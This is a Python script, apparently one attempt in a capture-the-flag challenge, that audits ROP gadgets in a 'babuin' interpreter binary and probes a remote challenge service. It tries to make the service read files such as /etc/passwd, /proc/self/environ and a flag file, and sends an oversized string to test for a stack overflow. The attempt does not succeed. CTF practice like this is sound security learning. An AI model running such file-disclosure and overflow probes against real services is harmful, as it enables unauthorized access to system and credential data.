#!/usr/bin/env python3
"""
Approach 04 — ROP audit + targeted logic
"""
import base64, socket, time, subprocess, os, random
from pwn import ELF, ROP, cyclic

REMOTE = ("tcp.sasc.tf", 31337)
BABUIN = "/home/kaizo/kapersky/pwn/babuin/babuin"

def send(code):
    b64 = base64.b64encode(code.encode()).decode()
    s = socket.create_connection(REMOTE, timeout=5)
    s.settimeout(2)
    s.sendall((b64 + "\n").encode())
    time.sleep(0.9)
    data = b""
    try:
        while True:
            c = s.recv(4096)
            if not c:
                break
            data += c
    except:
        pass
    s.close()
    return data.decode(errors="ignore")

def local_run(code):
    open('/tmp/a.bbn','w').write(code)
    r = subprocess.run([BABUIN, '/tmp/a.bbn'], capture_output=True, text=True, timeout=2)
    return r.stdout, r.stderr, r.returncode

print("=== ROP gadget audit ===")
e = ELF(BABUIN)
print(e.checksec())
try:
    rop = ROP(e)
    print("gadget pop rdi", hex(rop.find_gadget(['pop rdi','ret'])[0]))
    print("gadget pop rsi", hex(rop.find_gadget(['pop rsi','pop r15','ret'])[0]))
    print("gadget ret", hex(rop.find_gadget(['ret'])[0]))
except Exception as ex:
    print("ROP error", ex)
for addr in e.search(b'\x0f\x05'):
    print("syscall at", hex(addr))
    break
# Find bss
print("bss", hex(e.bss()))
print("read", hex(e.symbols.get('_ZNSi3getERc', 0)) if '_ZNSi3getERc' in e.symbols else "not found")

print("\n=== Targeted logic attempts ===")
# Try to read flag via input with separator that is flag content? Not
# Try to use forage with wrapper that makes flag valid via string literal
# Test if flag file can be read as string via eval with input that is flag path

# Try to use babuin's hash of a string that is flag-like
code = 'babuin main()\n\tbanana s = hash("sasc{test}")\n\toutput(s)\n\thoard 0\n'
print("hash test", local_run(code))

# Try to use eval with input that is flag path
code2 = 'babuin main()\n\tbanana s = eval("\\"hi\\"")\n\toutput(s)\n\thoard 0\n'
print("eval test", local_run(code2))

# Try to use output with format and array that contains flag-like string
code3 = 'babuin main()\n\tbanana a = ["sasc{", "flag}"]\n\toutput(join(a, ""))\n\thoard 0\n'
print("join test", local_run(code3))

# Try to use for loop with input to read flag via stdin if we send flag as input
code4 = 'babuin main()\n\tbanana s = input()\n\toutput(s)\n\thoard 0\n'
# This would just echo what we send, not flag

print("\n=== Remote logic attempt: try to output flag via hash if we could get flag as string ===")
# We can't get flag as string, but we can try to see if any file in /app when foraged gives hi and contains flag
candidates = ["/app/flag.txt", "/app/babuin", "/app/run", "/etc/hosts", "/etc/passwd", "/proc/self/environ", "/proc/self/cmdline", "/tmp/test"]
for p in candidates:
    resp = send(f'forage "{p}"\nbabuin main()\n\toutput("hi")\n\thoard 0\n')
    print(f"{p}: {resp[:120]!r}")
    time.sleep(0.3)

print("\n=== Try to create a valid Babuin file that contains flag as string via input ===")
# Try to use eval with a string that is constructed from input that is flag
# Not possible without flag

print("\n=== Try large payload for stack overflow ===")
long_code = 'babuin main()\n\tbanana s = "' + 'A'*6000 + '"\n\toutput(s)\n\thoard 0\n'
print("large string", local_run(long_code)[1][:200])

# Try many forages
many_forage = ""
for i in range(50):
    many_forage += f'forage "/tmp/a{i}.bbn"\n'
many_forage += 'babuin main()\n\toutput("hi")\n\thoard 0\n'
print("many forage", local_run(many_forage)[1][:200])

print("\nDone - no ROP without overflow")
